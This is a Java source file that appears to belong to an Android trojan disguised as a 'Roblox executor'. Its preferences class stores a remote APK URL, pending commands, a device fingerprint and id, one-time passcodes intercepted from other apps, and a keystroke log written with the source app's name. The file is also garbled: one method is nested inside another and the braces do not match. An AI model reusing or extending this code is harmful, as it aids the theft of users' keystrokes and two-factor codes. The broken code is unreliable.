package com.roblox.executor;

import android.content.Context;
import android.content.SharedPreferences;

import java.io.File;
import java.io.FileWriter;

public final class Prefs {

    private static final String FILE = "troia";

    private static SharedPreferences sp(Context c) {
        return c.getApplicationContext().getSharedPreferences(FILE, Context.MODE_PRIVATE);
    }

    public static String magic(Context c) {
        String v = sp(c).getString("magic", "TROIA");
        return v == null || v.isEmpty() ? "TROIA" : v;
    }
    public static void setMagic(Context c, String v) { sp(c).edit().putString("magic", v).apply(); }

    public static String key(Context c) { return sp(c).getString("key", ""); }
    public static void setKey(Context c, String v) { sp(c).edit().putString("key", v).apply(); }

    public static String apkUrl(Context c) { return sp(c).getString("apk_url", ""); }
    public static void setApkUrl(Context c, String v) { sp(c).edit().putString("apk_url", v).apply(); }

    public static String lastCmd(Context c) { return sp(c).getString("last_cmd", ""); }
    public static void setLastCmd(Context c, String v) { sp(c).edit().putString("last_cmd", v).apply(); }

    public static boolean installed(Context c) { return sp(c).getBoolean("installed", false); }
    public static void setInstalled(Context c, boolean v) { sp(c).edit().putBoolean("installed", v).apply(); }

    public static String launcher(Context c) { return sp(c).getString("launcher", ""); }
    public static void setLauncher(Context c, String v) { sp(c).edit().putString("launcher", v).apply(); }

    public static String state(Context c) { return sp(c).getString("state", "idle"); }
    public static void setState(Context c, String v) { sp(c).edit().putString("state", v).apply(); }

    public static long start(Context c) { return sp(c).getLong("start", 0L); }
    public static void setStart(Context c, long v) { sp(c).edit().putLong("start", v).apply(); }

    public static String fp(Context c) { return sp(c).getString("fp", ""); }
    public static void setFp(Context c, String v) { sp(c).edit().putString("fp", v).apply(); }

    public static void setOtp(Context c, String pkg, String code, String full) {
        public static String id(Context c) {
        String v = sp(c).getString("id", "");
        if (v == null || v.isEmpty()) {
            v = java.util.UUID.randomUUID().toString().replace("-", "").substring(0, 16);
            sp(c).edit().putString("id", v).apply();
        }
        return v;
                                }
        sp(c).edit()
                .putString("otp_code", code)
                .putString("otp_pkg", pkg)
                .putString("otp_full", full)
                .putLong("otp_time", System.currentTimeMillis())
                .apply();
    }

    public static void appendKeylog(Context c, String pkg, String text) {
        try {
            File f = new File(c.getApplicationContext().getFilesDir(), "keylog.txt");
            FileWriter w = new FileWriter(f, true);
            w.write(System.currentTimeMillis() + " | " + pkg + " | " + text + "\n");
            w.close();
        } catch (Exception ignored) {}
    }
}
